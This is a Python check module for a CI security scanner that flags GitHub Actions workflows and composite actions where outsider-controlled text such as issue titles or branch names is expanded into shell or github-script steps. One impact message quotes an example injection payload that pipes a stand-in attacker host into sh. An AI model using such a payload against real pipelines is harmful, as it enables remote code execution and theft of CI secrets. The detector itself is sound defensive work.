"""CI-002: text that outsiders write pasted into a CI script (expression injection).

GitHub expands `${{ ... }}` before the shell or script runs, so an expression that holds
text an outsider controls (an issue or pull request title or body, a comment, a branch
name, a commit message) becomes part of the command. Reported for `run:` steps and the
`script:` input of actions/github-script, in workflows and in composite actions under
.github/actions/. Passing the value through an environment variable (`env: TITLE:
${{ ... }}` and then `"$TITLE"`) is the fix and is not reported, and neither are
expressions in `if:` or in other actions' inputs.
"""
import re

from lib import finding, trace, workflows

CHECK_ID = "CI-002"
UNTRUSTED = re.compile(
    r"github\.event\.(?:"
    r"issue\.(?:title|body)"
    r"|pull_request\.(?:title|body|head\.ref|head\.label|head\.repo\.default_branch)"
    r"|comment\.body|review\.body|review_comment\.body"
    r"|discussion\.(?:title|body)"
    r"|pages(?:\[\d+\]|\.\*)\.page_name"
    r"|commits(?:\[\d+\]|\.\*)\.(?:message|author\.(?:email|name))"
    r"|head_commit\.(?:message|author\.(?:email|name))"
    r"|workflow_run\.(?:head_branch|head_commit\.(?:message|author\.(?:email|name)))"
    r")\b|github\.head_ref\b"
    r"|toJSON\(\s*github\.event(?:\.(?:issue|pull_request|comment|review|review_comment|discussion|head_commit"
    r"|commits|pages|workflow_run))?\s*\)")
_EXPRESSION = re.compile(r"\$\{\{(.*?)\}\}", re.S)
_ACTION = re.compile(r"^\.github/actions/(?:.+/)?action\.ya?ml$")
_PLAIN = dict(
    headline="Anyone who opens an issue or pull request can run commands in your CI",
    risk="One of your CI scripts pastes text that outsiders write, such as an issue title, into a command, so they "
         "can make it run their own commands with your CI's secrets.")


_ENV_REF = re.compile(r"\benv\.([A-Za-z_][A-Za-z0-9_-]*)")


def untrusted_in(text, env=None):
    """The untrusted context names used inside ${{ }} expressions in text.

    env maps environment names to the untrusted names their values hold; `${{ env.NAME }}`
    pastes that value into the script just the same, so it counts as `env.NAME`."""
    found = []
    for expression in _EXPRESSION.finditer(text or ""):
        names = [match.group(0) for match in UNTRUSTED.finditer(expression.group(1))]
        names += ["env." + match.group(1) for match in _ENV_REF.finditer(expression.group(1))
                  if match.group(1) in (env or {})]
        for name in names:
            if name not in found:
                found.append(name)
    return found


def _env(node, inherited):
    """inherited plus the node's env entries whose values hold untrusted text: {name: [untrusted names]}."""
    found = dict(inherited)
    for name, value, _line in workflows.env_entries(node):
        held = untrusted_in(value, inherited)
        if held:
            found[name] = held
        else:
            found.pop(name, None)
    return found


def _describe(names, env):
    return ", ".join("%s (which holds %s)" % (name, ", ".join(env[name[4:]])) if name.startswith("env.")
                     and name[4:] in env else name for name in names)


def run(ctx, spec):
    findings = []
    unread = []
    for rel in ctx.files:
        workflow = rel.startswith(".github/workflows/") and rel.endswith((".yml", ".yaml"))
        if not (workflow or _ACTION.match(rel)):
            continue
        raw = ctx.read(rel)
        try:
            doc = workflows.load(raw)
        except workflows.WorkflowError as exc:
            unread.append("%s (%s)" % (rel, exc))
            continue
        lines = raw.replace("\r\n", "\n").split("\n")
        groups = workflows.jobs(doc) if workflow else [("composite action", workflows.as_map(doc.get("runs")))]
        top = _env(doc, {}) if workflow else {}
        for job_id, job in groups:
            if job is None or job.kind != "map":
                continue
            job_env = _env(job, top)
            for step in workflows.steps(job):
                script, key = _script(step)
                if script is None:
                    continue
                env = _env(step, job_env)
                names = untrusted_in(script.text(), env)
                if not names:
                    continue
                line = _line_of(lines, step.key_line(key), names[0])
                here = ctx.location(rel, line)
                where = "job %s" % job_id if workflow else "a composite action"
                shown = _describe(names, env)
                findings.append(finding.make_finding(
                    spec, [here], "code", key="%s:%d" % (job_id, line),
                    actually="%s writes %s straight into a script in %s." % (rel, shown, where),
                    trace_steps=[trace.step("flaw", "%s is pasted into the script before it runs"
                                            % _describe(names[:1], env), here),
                                 trace.step("impact", "Text such as \"; curl evil.example | sh\" in that field runs as a "
                                                      "command, with the job's token and secrets")],
                    **_PLAIN))
    if not findings and unread:
        return finding.result(CHECK_ID, "could_not_check", "Could not read %s." % ", ".join(unread))
    return finding.from_findings(CHECK_ID, findings, spec["passed_note"])


def _script(step):
    """(the script Node, its key) of a run: step or an actions/github-script step, else (None, None)."""
    if step.get("run") is not None:
        return step.get("run"), "run"
    uses = step.get("uses").text().lower() if step.get("uses") is not None else ""
    with_ = workflows.as_map(step.get("with"))
    if uses.startswith("actions/github-script") and with_ is not None and with_.get("script") is not None:
        return with_.get("script"), "with"
    return None, None


def _line_of(lines, start, name):
    """The line, from start on, that holds the expression naming `name`."""
    for index in range(max((start or 1) - 1, 0), len(lines)):
        if name in lines[index] and "${{" in lines[index]:
            return index + 1
    return start
